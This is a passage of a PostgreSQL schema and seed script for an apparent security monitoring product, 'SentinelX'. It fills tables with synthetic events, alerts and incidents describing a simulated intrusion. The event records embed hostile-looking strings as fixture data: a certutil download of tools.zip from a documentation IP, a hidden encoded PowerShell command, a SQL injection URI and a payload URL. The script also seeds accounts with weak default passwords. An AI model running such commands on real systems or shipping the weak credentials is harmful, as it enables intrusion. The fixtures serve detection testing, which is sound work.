-- =============================================================================
-- SentinelX PostgreSQL Initialization & Seed Script
-- =============================================================================

CREATE EXTENSION IF NOT EXISTS pgcrypto;

-- =============================================================================
-- Schema Definition
-- =============================================================================

CREATE TABLE IF NOT EXISTS users (
    id UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    email VARCHAR(255) UNIQUE NOT NULL,
    name VARCHAR(255) NOT NULL,
    hashed_password VARCHAR(255) NOT NULL,
    role VARCHAR(50) NOT NULL DEFAULT 'analyst',
    is_active BOOLEAN NOT NULL DEFAULT true,
    created_at TIMESTAMPTZ NOT NULL DEFAULT NOW()
);

CREATE TABLE IF NOT EXISTS log_sources (
    id UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    name VARCHAR(255) NOT NULL,
    source_type VARCHAR(100) NOT NULL,
    config JSONB NOT NULL DEFAULT '{}'::jsonb,
    status VARCHAR(50) NOT NULL DEFAULT 'active',
    created_at TIMESTAMPTZ NOT NULL DEFAULT NOW()
);

CREATE TABLE IF NOT EXISTS security_events (
    id UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    source_id UUID REFERENCES log_sources(id) ON DELETE SET NULL,
    event_type VARCHAR(100) NOT NULL,
    severity VARCHAR(50) NOT NULL,
    timestamp TIMESTAMPTZ NOT NULL DEFAULT NOW(),
    source_ip VARCHAR(45),
    dest_ip VARCHAR(45),
    user_name VARCHAR(255),
    raw_data JSONB NOT NULL DEFAULT '{}'::jsonb,
    normalized_data JSONB NOT NULL DEFAULT '{}'::jsonb,
    created_at TIMESTAMPTZ NOT NULL DEFAULT NOW()
);

CREATE TABLE IF NOT EXISTS alerts (
    id UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    event_id UUID REFERENCES security_events(id) ON DELETE CASCADE,
    rule_name VARCHAR(255) NOT NULL,
    severity VARCHAR(50) NOT NULL,
    risk_score INTEGER NOT NULL DEFAULT 0,
    mitre_tactic VARCHAR(100),
    mitre_technique VARCHAR(100),
    status VARCHAR(50) NOT NULL DEFAULT 'new',
    assigned_to UUID REFERENCES users(id) ON DELETE SET NULL,
    ai_explanation TEXT,
    created_at TIMESTAMPTZ NOT NULL DEFAULT NOW()
);

CREATE TABLE IF NOT EXISTS incidents (
    id UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    title VARCHAR(255) NOT NULL,
    description TEXT,
    severity VARCHAR(50) NOT NULL,
    status VARCHAR(50) NOT NULL DEFAULT 'open',
    assigned_to UUID REFERENCES users(id) ON DELETE SET NULL,
    created_at TIMESTAMPTZ NOT NULL DEFAULT NOW(),
    updated_at TIMESTAMPTZ NOT NULL DEFAULT NOW()
);

CREATE TABLE IF NOT EXISTS incident_events (
    id UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    incident_id UUID NOT NULL REFERENCES incidents(id) ON DELETE CASCADE,
    event_id UUID NOT NULL REFERENCES security_events(id) ON DELETE CASCADE,
    UNIQUE (incident_id, event_id)
);

CREATE TABLE IF NOT EXISTS response_actions (
    id UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    incident_id UUID NOT NULL REFERENCES incidents(id) ON DELETE CASCADE,
    action_type VARCHAR(100) NOT NULL,
    target VARCHAR(255) NOT NULL,
    parameters JSONB NOT NULL DEFAULT '{}'::jsonb,
    status VARCHAR(50) NOT NULL DEFAULT 'pending',
    approved_by UUID REFERENCES users(id) ON DELETE SET NULL,
    executed_at TIMESTAMPTZ,
    created_at TIMESTAMPTZ NOT NULL DEFAULT NOW()
);

CREATE TABLE IF NOT EXISTS threat_indicators (
    id UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    indicator_type VARCHAR(50) NOT NULL,
    value VARCHAR(512) NOT NULL,
    reputation_score INTEGER NOT NULL DEFAULT 0,
    source VARCHAR(100),
    tags JSONB NOT NULL DEFAULT '[]'::jsonb,
    first_seen TIMESTAMPTZ NOT NULL DEFAULT NOW(),
    last_seen TIMESTAMPTZ NOT NULL DEFAULT NOW(),
    UNIQUE (indicator_type, value)
);

-- =============================================================================
-- Indexes
-- =============================================================================

CREATE INDEX IF NOT EXISTS idx_security_events_timestamp ON security_events(timestamp);
CREATE INDEX IF NOT EXISTS idx_security_events_event_type ON security_events(event_type);
CREATE INDEX IF NOT EXISTS idx_security_events_source_ip ON security_events(source_ip);
CREATE INDEX IF NOT EXISTS idx_security_events_source_id ON security_events(source_id);

CREATE INDEX IF NOT EXISTS idx_alerts_status ON alerts(status);
CREATE INDEX IF NOT EXISTS idx_alerts_severity ON alerts(severity);
CREATE INDEX IF NOT EXISTS idx_alerts_created_at ON alerts(created_at);
CREATE INDEX IF NOT EXISTS idx_alerts_event_id ON alerts(event_id);

CREATE INDEX IF NOT EXISTS idx_incidents_status ON incidents(status);
CREATE INDEX IF NOT EXISTS idx_incident_events_incident_id ON incident_events(incident_id);
CREATE INDEX IF NOT EXISTS idx_incident_events_event_id ON incident_events(event_id);
CREATE INDEX IF NOT EXISTS idx_response_actions_incident_id ON response_actions(incident_id);
CREATE INDEX IF NOT EXISTS idx_threat_indicators_value ON threat_indicators(value);

-- =============================================================================
-- Seed Data (Idempotent)
-- =============================================================================

DO $$
DECLARE
    v_admin_id   UUID;
    v_analyst_id UUID;
    v_fw_id      UUID;
    v_ids_id     UUID;
    v_win_id     UUID;

    v_evt_01 UUID;
    v_evt_02 UUID;
    v_evt_03 UUID;
    v_evt_04 UUID;
    v_evt_05 UUID;
    v_evt_06 UUID;
    v_evt_07 UUID;
    v_evt_08 UUID;
    v_evt_09 UUID;
    v_evt_10 UUID;
    v_evt_11 UUID;
    v_evt_12 UUID;
    v_evt_13 UUID;
    v_evt_14 UUID;
    v_evt_15 UUID;
    v_evt_16 UUID;
    v_evt_17 UUID;
    v_evt_18 UUID;
    v_evt_19 UUID;
    v_evt_20 UUID;
    v_evt_21 UUID;
    v_evt_22 UUID;
    v_evt_23 UUID;
    v_evt_24 UUID;

    v_inc_01 UUID;
    v_inc_02 UUID;
    v_inc_03 UUID;
BEGIN
    -- -------------------------------------------------------------------------
    -- 1. Seed Users
    -- -------------------------------------------------------------------------
    INSERT INTO users (id, email, name, hashed_password, role, is_active)
    VALUES (
        gen_random_uuid(),
        'admin@sentinelx.io',
        'Alex Mercer (SOC Admin)',
        crypt('admin123', gen_salt('bf', 12)),
        'admin',
        true
    )
    ON CONFLICT (email) DO NOTHING;

    INSERT INTO users (id, email, name, hashed_password, role, is_active)
    VALUES (
        gen_random_uuid(),
        'analyst@sentinelx.io',
        'Maya Lin (Senior Analyst)',
        crypt('analyst123', gen_salt('bf', 12)),
        'analyst',
        true
    )
    ON CONFLICT (email) DO NOTHING;

    SELECT id INTO v_admin_id FROM users WHERE email = 'admin@sentinelx.io';
    SELECT id INTO v_analyst_id FROM users WHERE email = 'analyst@sentinelx.io';

    -- -------------------------------------------------------------------------
    -- 2. Seed Threat Indicators (6 Known Bad IPs + Domain + Malware Hash)
    -- -------------------------------------------------------------------------
    INSERT INTO threat_indicators (id, indicator_type, value, reputation_score, source, tags, first_seen, last_seen)
    VALUES
        (gen_random_uuid(), 'ip', '198.51.100.45', 96, 'AbuseIPDB', '["ssh-bruteforce", "credential-stuffing", "botnet"]'::jsonb, NOW() - INTERVAL '14 days', NOW() - INTERVAL '25 minutes'),
        (gen_random_uuid(), 'ip', '203.0.113.88', 92, 'AlienVault OTX', '["c2-server", "cobalt-strike", "apt"]'::jsonb, NOW() - INTERVAL '10 days', NOW() - INTERVAL '40 minutes'),
        (gen_random_uuid(), 'ip', '192.0.2.154', 85, 'EmergingThreats', '["port-scanner", "masscan", "recon"]'::jsonb, NOW() - INTERVAL '7 days', NOW() - INTERVAL '2 hours'),
        (gen_random_uuid(), 'ip', '198.51.100.199', 89, 'FeodoTracker', '["exfiltration", "tor-exit", "malware"]'::jsonb, NOW() - INTERVAL '21 days', NOW() - INTERVAL '1 hour'),
        (gen_random_uuid(), 'ip', '203.0.113.210', 78, 'VirusTotal', '["rdp-scanner", "brute-force"]'::jsonb, NOW() - INTERVAL '5 days', NOW() - INTERVAL '3 hours'),
        (gen_random_uuid(), 'ip', '192.0.2.77', 94, 'Spamhaus DROP', '["ransomware-c2", "drop-list"]'::jsonb, NOW() - INTERVAL '30 days', NOW() - INTERVAL '50 minutes'),
        (gen_random_uuid(), 'domain', 'cdn-telemetry-update.badactor.example', 91, 'AlienVault OTX', '["dns-tunneling", "c2-domain"]'::jsonb, NOW() - INTERVAL '4 days', NOW() - INTERVAL '35 minutes'),
        (gen_random_uuid(), 'sha256', 'e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855', 98, 'VirusTotal', '["mimikatz", "credential-dumper"]'::jsonb, NOW() - INTERVAL '12 days', NOW() - INTERVAL '2 hours')
    ON CONFLICT (indicator_type, value) DO NOTHING;

    -- Skip seeding events/alerts/incidents if already seeded
    IF EXISTS (SELECT 1 FROM log_sources LIMIT 1) THEN
        RETURN;
    END IF;

    -- -------------------------------------------------------------------------
    -- 3. Seed 3 Log Sources (Firewall, IDS, Windows Server)
    -- -------------------------------------------------------------------------
    INSERT INTO log_sources (id, name, source_type, config, status)
    VALUES (
        gen_random_uuid(),
        'Perimeter Palo Alto Firewall',
        'Firewall',
        '{"protocol": "syslog", "port": 514, "format": "CEF", "vendor": "Palo Alto Networks", "zone": "perimeter"}'::jsonb,
        'active'
    )
    RETURNING id INTO v_fw_id;

    INSERT INTO log_sources (id, name, source_type, config, status)
    VALUES (
        gen_random_uuid(),
        'Core Network Suricata IDS',
        'IDS',
        '{"engine": "suricata", "format": "eve-json", "interface": "eth0", "ruleset": "emerging-threats-open"}'::jsonb,
        'active'
    )
    RETURNING id INTO v_ids_id;

    INSERT INTO log_sources (id, name, source_type, config, status)
    VALUES (
        gen_random_uuid(),
        'DC01 Windows Server',
        'Windows Server',
        '{"collector": "winlogbeat", "channels": ["Security", "System", "Microsoft-Windows-Sysmon/Operational"], "hostname": "DC01.corp.local"}'::jsonb,
        'active'
    )
    RETURNING id INTO v_win_id;

    -- -------------------------------------------------------------------------
    -- 4. Seed 24 Realistic Security Events
    -- -------------------------------------------------------------------------
    INSERT INTO security_events (id, source_id, event_type, severity, timestamp, source_ip, dest_ip, user_name, raw_data, normalized_data)
    VALUES (
        gen_random_uuid(), v_win_id, 'failed_login', 'high', NOW() - INTERVAL '45 minutes',
        '198.51.100.45', '10.0.10.15', 'administrator',
        '{"event_id": 4625, "host": "DC01", "logon_type": 10, "failure_reason": "Unknown user name or bad password", "attempts": 48}'::jsonb,
        '{"category": "authentication", "outcome": "failure", "protocol": "RDP", "attempt_count": 48}'::jsonb
    ) RETURNING id INTO v_evt_01;

    INSERT INTO security_events (id, source_id, event_type, severity, timestamp, source_ip, dest_ip, user_name, raw_data, normalized_data)
    VALUES (
        gen_random_uuid(), v_win_id, 'failed_login', 'high', NOW() - INTERVAL '42 minutes',
        '198.51.100.45', '10.0.10.15', 'svc_backup',
        '{"event_id": 4625, "host": "DC01", "logon_type": 3, "failure_reason": "Account locked out", "attempts": 32}'::jsonb,
        '{"category": "authentication", "outcome": "failure", "protocol": "SMB", "attempt_count": 32}'::jsonb
    ) RETURNING id INTO v_evt_02;

    INSERT INTO security_events (id, source_id, event_type, severity, timestamp, source_ip, dest_ip, user_name, raw_data, normalized_data)
    VALUES (
        gen_random_uuid(), v_win_id, 'anomalous_login', 'critical', NOW() - INTERVAL '38 minutes',
        '198.51.100.45', '10.0.10.15', 'svc_backup',
        '{"event_id": 4624, "host": "DC01", "logon_type": 10, "workstation": "UNKNOWN-EXT", "geo": "RO"}'::jsonb,
        '{"category": "authentication", "outcome": "success", "after_failures": true, "risk": "credential_compromise"}'::jsonb
    ) RETURNING id INTO v_evt_03;

    INSERT INTO security_events (id, source_id, event_type, severity, timestamp, source_ip, dest_ip, user_name, raw_data, normalized_data)
    VALUES (
        gen_random_uuid(), v_win_id, 'suspicious_process', 'critical', NOW() - INTERVAL '35 minutes',
        '10.0.10.15', '10.0.10.15', 'svc_backup',
        '{"event_id": 1, "process": "powershell.exe", "parent": "winlogon.exe", "command_line": "powershell.exe -NoP -NonI -W Hidden -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA..."}'::jsonb,
        '{"category": "process", "encoded_command": true, "binary": "powershell.exe"}'::jsonb
    ) RETURNING id INTO v_evt_04;

    INSERT INTO security_events (id, source_id, event_type, severity, timestamp, source_ip, dest_ip, user_name, raw_data, normalized_data)
    VALUES (
        gen_random_uuid(), v_win_id, 'privilege_escalation', 'critical', NOW() - INTERVAL '30 minutes',
        '10.0.10.15', '10.0.10.15', 'svc_backup',
        '{"event_id": 4672, "host": "DC01", "privileges": ["SeDebugPrivilege", "SeTcbPrivilege"], "target_process": "lsass.exe"}'::jsonb,
        '{"category": "privilege", "lsass_access": true, "tool_signature": "mimikatz_behavior"}'::jsonb
    ) RETURNING id INTO v_evt_05;

    INSERT INTO security_events (id, source_id, event_type, severity, timestamp, source_ip, dest_ip, user_name, raw_data, normalized_data)
    VALUES (
        gen_random_uuid(), v_ids_id, 'c2_communication', 'critical', NOW() - INTERVAL '25 minutes',
        '10.0.20.44', '203.0.113.88', 'jdoe',
        '{"signature": "ET MALWARE Cobalt Strike Beacon HTTP", "sid": 2031201, "dest_port": 443, "ja3": "72a589da586844d7f0818ce684948eea"}'::jsonb,
        '{"category": "network", "direction": "outbound", "beacon_interval_sec": 60, "threat_family": "CobaltStrike"}'::jsonb
    ) RETURNING id INTO v_evt_06;

    INSERT INTO security_events (id, source_id, event_type, severity, timestamp, source_ip, dest_ip, user_name, raw_data, normalized_data)
    VALUES (
        gen_random_uuid(), v_ids_id, 'dns_tunneling', 'high', NOW() - INTERVAL '22 minutes',
        '10.0.20.44', '10.0.10.2', 'jdoe',
        '{"query": "a9f4c28e7b1104.cdn-telemetry-update.badactor.example", "qtype": "TXT", "entropy": 4.42, "packets": 184}'::jsonb,
        '{"category": "dns", "high_entropy": true, "suspicious_domain": "cdn-telemetry-update.badactor.example"}'::jsonb
    ) RETURNING id INTO v_evt_07;

    INSERT INTO security_events (id, source_id, event_type, severity, timestamp, source_ip, dest_ip, user_name, raw_data, normalized_data)
    VALUES (
        gen_random_uuid(), v_fw_id, 'data_exfiltration', 'high', NOW() - INTERVAL '18 minutes',
        '10.0.20.44', '198.51.100.199', 'jdoe',
        '{"action": "allow", "bytes_out": 842510336, "bytes_in": 14200, "dest_port": 8443, "app": "ssl"}'::jsonb,
        '{"category": "network", "outbound_mb": 803.5, "anomaly_ratio": 59.3}'::jsonb
    ) RETURNING id INTO v_evt_08;

    INSERT INTO security_events (id, source_id, event_type, severity, timestamp, source_ip, dest_ip, user_name, raw_data, normalized_data)
    VALUES (
        gen_random_uuid(), v_ids_id, 'port_scan', 'medium', NOW() - INTERVAL '2 hours',
        '192.0.2.154', '10.0.10.0', NULL,
        '{"signature": "ET SCAN Nmap SYN Scan", "ports_scanned": [22, 80, 443, 445, 3389, 5985, 8080], "packet_count": 4210}'::jsonb,
        '{"category": "reconnaissance", "scan_type": "TCP_SYN", "unique_ports": 1024}'::jsonb
    ) RETURNING id INTO v_evt_09;

    INSERT INTO security_events (id, source_id, event_type, severity, timestamp, source_ip, dest_ip, user_name, raw_data, normalized_data)
    VALUES (
        gen_random_uuid(), v_win_id, 'file_access', 'high', NOW() - INTERVAL '1 hour 40 minutes',
        '10.0.20.78', '10.0.10.22', 'mchen',
        '{"event_id": 5145, "share_name": "\\\\FS01\\Finance$", "relative_target": "Q4_Payroll_Executive.xlsx", "access_mask": "0x1"}'::jsonb,
        '{"category": "file", "sensitivity": "confidential", "operation": "read", "share": "Finance$"}'::jsonb
    ) RETURNING id INTO v_evt_10;

    INSERT INTO security_events (id, source_id, event_type, severity, timestamp, source_ip, dest_ip, user_name, raw_data, normalized_data)
    VALUES (
        gen_random_uuid(), v_win_id, 'lateral_movement', 'high', NOW() - INTERVAL '55 minutes',
        '10.0.20.44', '10.0.10.22', 'jdoe',
        '{"event_id": 7045, "service_name": "PSEXESVC", "service_file": "%SystemRoot%\\PSEXESVC.exe", "target_host": "FS01"}'::jsonb,
        '{"category": "lateral_movement", "tool": "PsExec", "target_host": "FS01"}'::jsonb
    ) RETURNING id INTO v_evt_11;

    INSERT INTO security_events (id, source_id, event_type, severity, timestamp, source_ip, dest_ip, user_name, raw_data, normalized_data)
    VALUES (
        gen_random_uuid(), v_win_id, 'persistence_attempt', 'medium', NOW() - INTERVAL '50 minutes',
        '10.0.20.44', '10.0.20.44', 'jdoe',
        '{"event_id": 13, "target_object": "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\UpdaterSvc", "details": "C:\\ProgramData\\svchost_upd.exe"}'::jsonb,
        '{"category": "persistence", "registry_key": "Run", "suspicious_path": "C:\\ProgramData"}'::jsonb
    ) RETURNING id INTO v_evt_12;

    INSERT INTO security_events (id, source_id, event_type, severity, timestamp, source_ip, dest_ip, user_name, raw_data, normalized_data)
    VALUES (
        gen_random_uuid(), v_fw_id, 'firewall_block', 'medium', NOW() - INTERVAL '3 hours',
        '203.0.113.210', '10.0.10.18', NULL,
        '{"action": "deny", "dest_port": 3389, "protocol": "TCP", "rule": "DENY-EXT-RDP", "hits": 129}'::jsonb,
        '{"category": "network", "action": "blocked", "service": "RDP"}'::jsonb
    ) RETURNING id INTO v_evt_13;

    INSERT INTO security_events (id, source_id, event_type, severity, timestamp, source_ip, dest_ip, user_name, raw_data, normalized_data)
    VALUES (
        gen_random_uuid(), v_ids_id, 'malware_detected', 'critical', NOW() - INTERVAL '48 minutes',
        '192.0.2.77', '10.0.20.44', 'jdoe',
        '{"signature": "ET TROJAN Ransomware Payload Download", "url": "http://192.0.2.77/stage2.bin", "sha256": "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"}'::jsonb,
        '{"category": "malware", "payload": "stage2.bin", "ioc_match": true}'::jsonb
    ) RETURNING id INTO v_evt_14;

    INSERT INTO security_events (id, source_id, event_type, severity, timestamp, source_ip, dest_ip, user_name, raw_data, normalized_data)
    VALUES (
        gen_random_uuid(), v_win_id, 'suspicious_process', 'medium', NOW() - INTERVAL '4 hours',
        '10.0.20.91', '10.0.20.91', 'rpatel',
        '{"event_id": 1, "process": "certutil.exe", "command_line": "certutil.exe -urlcache -split -f http://192.0.2.154/tools.zip C:\\Users\\Public\\tools.zip"}'::jsonb,
        '{"category": "process", "lolbin": "certutil.exe", "remote_download": true}'::jsonb
    ) RETURNING id INTO v_evt_15;

    INSERT INTO security_events (id, source_id, event_type, severity, timestamp, source_ip, dest_ip, user_name, raw_data, normalized_data)
    VALUES (
        gen_random_uuid(), v_fw_id, 'firewall_block', 'low', NOW() - INTERVAL '5 hours',
        '192.0.2.154', '10.0.10.5', NULL,
        '{"action": "deny", "dest_port": 22, "protocol": "TCP", "rule": "DENY-EXT-SSH", "hits": 15}'::jsonb,
        '{"category": "network", "action": "blocked", "service": "SSH"}'::jsonb
    ) RETURNING id INTO v_evt_16;

    INSERT INTO security_events (id, source_id, event_type, severity, timestamp, source_ip, dest_ip, user_name, raw_data, normalized_data)
    VALUES (
        gen_random_uuid(), v_win_id, 'file_access', 'medium', NOW() - INTERVAL '6 hours',
        '10.0.20.112', '10.0.10.22', 'kwhite',
        '{"event_id": 4663, "object_name": "C:\\Shares\\HR\\Employee_SSN_Export.csv", "access_mask": "0x2", "process": "explorer.exe"}'::jsonb,
        '{"category": "file", "sensitivity": "pii", "operation": "read_write"}'::jsonb
    ) RETURNING id INTO v_evt_17;

    INSERT INTO security_events (id, source_id, event_type, severity, timestamp, source_ip, dest_ip, user_name, raw_data, normalized_data)
    VALUES (
        gen_random_uuid(), v_ids_id, 'web_attack', 'high', NOW() - INTERVAL '7 hours',
        '203.0.113.210', '10.0.30.10', NULL,
        '{"signature": "ET WEB_SERVER SQL Injection Attempt", "uri": "/api/users?id=1 UNION SELECT password FROM users--", "http_status": 403}'::jsonb,
        '{"category": "web", "attack_type": "sqli", "blocked_by_waf": true}'::jsonb
    ) RETURNING id INTO v_evt_18;

    INSERT INTO security_events (id, source_id, event_type, severity, timestamp, source_ip, dest_ip, user_name, raw_data, normalized_data)
    VALUES (
        gen_random_uuid(), v_win_id, 'failed_login', 'low', NOW() - INTERVAL '8 hours',
        '10.0.20.55', '10.0.10.15', 'asmith',
        '{"event_id": 4625, "host": "DC01", "logon_type": 2, "failure_reason": "Bad password", "attempts": 2}'::jsonb,
        '{"category": "authentication", "outcome": "failure", "attempt_count": 2}'::jsonb
    ) RETURNING id INTO v_evt_19;

    INSERT INTO security_events (id, source_id, event_type, severity, timestamp, source_ip, dest_ip, user_name, raw_data, normalized_data)
    VALUES (
        gen_random_uuid(), v_win_id, 'account_modification', 'high', NOW() - INTERVAL '32 minutes',
        '10.0.10.15', '10.0.10.15', 'svc_backup',
        '{"event_id": 4728, "group_name": "Domain Admins", "member_added": "CN=temp_audit,CN=Users,DC=corp,DC=local"}'::jsonb,
        '{"category": "iam", "action": "group_member_added", "privileged_group": "Domain Admins"}'::jsonb
    ) RETURNING id INTO v_evt_20;

    INSERT INTO security_events (id, source_id, event_type, severity, timestamp, source_ip, dest_ip, user_name, raw_data, normalized_data)
    VALUES (
        gen_random_uuid(), v_fw_id, 'smb_enumeration', 'medium', NOW() - INTERVAL '1 hour 50 minutes',
        '10.0.20.78', '10.0.10.22', 'mchen',
        '{"action": "allow", "dest_port": 445, "protocol": "TCP", "shares_probed": 18}'::jsonb,
        '{"category": "discovery", "protocol": "SMB", "shares_enumerated": 18}'::jsonb
    ) RETURNING id INTO v_evt_21;

    INSERT INTO security_events (id, source_id, event_type, severity, timestamp, source_ip, dest_ip, user_name, raw_data, normalized_data)
    VALUES (
        gen_random_uuid(), v_ids_id, 'port_scan', 'low', NOW() - INTERVAL '10 hours',
        '10.0.40.9', '10.0.10.0', NULL,
        '{"signature": "Internal Vulnerability Scanner Activity", "scanner": "nessus-01", "ports_scanned": 500}'::jsonb,
        '{"category": "reconnaissance", "authorized_scanner": true}'::jsonb
    ) RETURNING id INTO v_evt_22;

    INSERT INTO security_events (id, source_id, event_type, severity, timestamp, source_ip, dest_ip, user_name, raw_data, normalized_data)
    VALUES (
        gen_random_uuid(), v_win_id, 'log_clearing', 'high', NOW() - INTERVAL '28 minutes',
        '10.0.10.15', '10.0.10.15', 'svc_backup',
        '{"event_id": 1102, "host": "DC01", "log_cleared": "Security", "subject_user": "svc_backup"}'::jsonb,
        '{"category": "defense_evasion", "audit_log_cleared": true}'::jsonb
    ) RETURNING id INTO v_evt_23;

    INSERT INTO security_events (id, source_id, event_type, severity, timestamp, source_ip, dest_ip, user_name, raw_data, normalized_data)
    VALUES (
        gen_random_uuid(), v_fw_id, 'firewall_allow', 'info', NOW() - INTERVAL '12 hours',
        '10.0.20.12', '172.217.14.206', 'lbrown',
        '{"action": "allow", "dest_port": 443, "protocol": "TCP", "app": "web-browsing", "bytes": 48200}'::jsonb,
        '{"category": "network", "action": "allowed", "baseline_traffic": true}'::jsonb
    ) RETURNING id INTO v_evt_24;

    -- -------------------------------------------------------------------------
    -- 5. Seed 12 Alerts with Varying Severities, Risk Scores & AI Explanations
    -- -------------------------------------------------------------------------
    INSERT INTO alerts (id, event_id, rule_name, severity, risk_score, mitre_tactic, mitre_technique, status, assigned_to, ai_explanation, created_at)
    VALUES
        (
            gen_random_uuid(), v_evt_03,
            'Brute Force Followed by Successful Privileged Logon',
            'critical', 96, 'Credential Access', 'T1110.001', 'investigating', v_analyst_id,
            'Source IP 198.51.100.45 (flagged in AbuseIPDB with score 96) generated 80 failed logon attempts across administrator and svc_backup before successfully authenticating as svc_backup via RDP on DC01. Immediate credential rotation and IP blocking are recommended.',
            NOW() - INTERVAL '37 minutes'
        ),
        (
            gen_random_uuid(), v_evt_05,
            'LSASS Credential Dumping Behavior Detected',
            'critical', 95, 'Credential Access', 'T1003.001', 'investigating', v_analyst_id,
            'Account svc_backup acquired SeDebugPrivilege and accessed lsass.exe memory on domain controller DC01 immediately following an anomalous external RDP logon. Pattern closely matches Mimikatz credential extraction.',
            NOW() - INTERVAL '29 minutes'
        ),
        (
            gen_random_uuid(), v_evt_06,
            'Cobalt Strike C2 Beacon Traffic Detected',
            'critical', 94, 'Command and Control', 'T1071.001', 'new', v_admin_id,
            'Workstation 10.0.20.44 (user jdoe) initiated periodic 60-second HTTPS beacons with a known Cobalt Strike JA3 fingerprint to threat-listed IP 203.0.113.88. Host isolation should be approved immediately.',
            NOW() - INTERVAL '24 minutes'
        ),
        (
            gen_random_uuid(), v_evt_20,
            'Unauthorized Domain Admins Group Addition',
            'critical', 93, 'Privilege Escalation', 'T1098', 'new', v_analyst_id,
            'Compromised service account svc_backup added account temp_audit to the Domain Admins security group on DC01. This indicates active domain persistence following credential theft.',
            NOW() - INTERVAL '31 minutes'
        ),
        (
            gen_random_uuid(), v_evt_14,
            'Malicious Stage-2 Payload Download from Known C2',
            'critical', 91, 'Execution', 'T1105', 'new', NULL,
            'Suricata IDS flagged an HTTP payload download from known ransomware C2 192.0.2.77 matching a high-confidence malicious SHA-256 indicator on endpoint 10.0.20.44.',
            NOW() - INTERVAL '47 minutes'
        ),
        (
            gen_random_uuid(), v_evt_04,
            'Obfuscated Encoded PowerShell Execution on Domain Controller',
            'high', 87, 'Execution', 'T1059.001', 'investigating', v_analyst_id,
            'PowerShell executed with -NoP -NonI -W Hidden -Enc flags on DC01 under svc_backup. Base64-encoded payloads spawned outside maintenance windows strongly correlate with post-exploitation staging.',
            NOW() - INTERVAL '34 minutes'
        ),
        (
            gen_random_uuid(), v_evt_08,
            'High-Volume Outbound Data Exfiltration to Tor Exit Node',
            'high', 85, 'Exfiltration', 'T1048.002', 'new', v_admin_id,
            'Endpoint 10.0.20.44 uploaded 803.5 MB over TCP/8443 to known threat IP 198.51.100.199 with an asymmetric outbound-to-inbound ratio of 59:1, signaling potential data staging and exfiltration.',
            NOW() - INTERVAL '17 minutes'
        ),
        (
            gen_random_uuid(), v_evt_23,
            'Windows Security Audit Log Cleared (Event ID 1102)',
            'high', 83, 'Defense Evasion', 'T1070.001', 'new', NULL,
            'The Security event log on DC01 was explicitly cleared by svc_backup shortly after Domain Admins group modification, a classic anti-forensics defense evasion tactic.',
            NOW() - INTERVAL '27 minutes'
        ),
        (
            gen_random_uuid(), v_evt_11,
            'Lateral Movement via PsExec Service Creation',
            'high', 79, 'Lateral Movement', 'T1021.002', 'investigating', v_analyst_id,
            'PsExec service (PSEXESVC) was installed on file server FS01 (10.0.10.22) originating from compromised workstation 10.0.20.44.',
            NOW() - INTERVAL '54 minutes'
        ),
        (
            gen_random_uuid(), v_evt_10,
            'Sensitive Finance Share Access Following SMB Enumeration',
            'medium', 66, 'Collection', 'T1039', 'investigating', v_analyst_id,
            'User mchen accessed Q4_Payroll_Executive.xlsx on \\\\FS01\\Finance$ shortly after probing 18 SMB shares, deviating from historical peer access baselines.',
            NOW() - INTERVAL '1 hour 38 minutes'
        ),
        (
            gen_random_uuid(), v_evt_09,
            'External TCP SYN Port Sweep Across Core Subnet',
            'medium', 58, 'Discovery', 'T1046', 'resolved', v_analyst_id,
            'Known scanner IP 192.0.2.154 probed 1,024 TCP ports on subnet 10.0.10.0/24. Perimeter deny policies mitigated unauthorized service exposure.',
            NOW() - INTERVAL '1 hour 55 minutes'
        ),
        (
            gen_random_uuid(), v_evt_22,
            'Internal Vulnerability Scanner Port Sweep',
            'low', 28, 'Discovery', 'T1046', 'false_positive', v_analyst_id,
            'Port scan originated from authorized asset nessus-01 (10.0.40.9) during scheduled weekly vulnerability assessment window.',
            NOW() - INTERVAL '9 hours 50 minutes'
        );

    -- -------------------------------------------------------------------------
    -- 6. Seed 3 Incidents
    -- -------------------------------------------------------------------------
    INSERT INTO incidents (id, title, description, severity, status, assigned_to, created_at, updated_at)
    VALUES (
        gen_random_uuid(),
        'DC01 Credential Compromise & Domain Persistence',
        'External attacker at 198.51.100.45 brute-forced svc_backup, authenticated to DC01, executed obfuscated PowerShell, dumped LSASS credentials, added temp_audit to Domain Admins, and cleared Security logs.',
        'critical',
        'investigating',
        v_analyst_id,
        NOW() - INTERVAL '35 minutes',
        NOW() - INTERVAL '10 minutes'
    ) RETURNING id INTO v_inc_01;

    INSERT INTO incidents (id, title, description, severity, status, assigned_to, created_at, updated_at)
    VALUES (
        gen_random_uuid(),
        'Workstation 10.0.20.44 Cobalt Strike C2 & Data Exfiltration',
        'Compromised endpoint 10.0.20.44 (user jdoe) downloaded stage-2 malware, established Cobalt Strike C2 beacons and DNS tunneling, moved laterally via PsExec to FS01, and exfiltrated 803.5 MB to 198.51.100.199.',
        'critical',
        'open',
        v_admin_id,
        NOW() - INTERVAL '25 minutes',
        NOW() - INTERVAL '5 minutes'
    ) RETURNING id INTO v_inc_02;

    INSERT INTO incidents (id, title, description, severity, status, assigned_to, created_at, updated_at)
    VALUES (
        gen_random_uuid(),
        'External Reconnaissance & Sensitive Share Enumeration',
        'External port scanning from 192.0.2.154 coincided with anomalous SMB share enumeration and confidential payroll file access on FS01.',
        'medium',
        'contained',
        v_analyst_id,
        NOW() - INTERVAL '1 hour 45 minutes',
        NOW() - INTERVAL '30 minutes'
    ) RETURNING id INTO v_inc_03;

    -- -------------------------------------------------------------------------
    -- 7. Link Events to Incidents
    -- -------------------------------------------------------------------------
    INSERT INTO incident_events (id, incident_id, event_id)
    VALUES
        (gen_random_uuid(), v_inc_01, v_evt_01),
        (gen_random_uuid(), v_inc_01, v_evt_02),
        (gen_random_uuid(), v_inc_01, v_evt_03),
        (gen_random_uuid(), v_inc_01, v_evt_04),
        (gen_random_uuid(), v_inc_01, v_evt_05),
        (gen_random_uuid(), v_inc_01, v_evt_20),
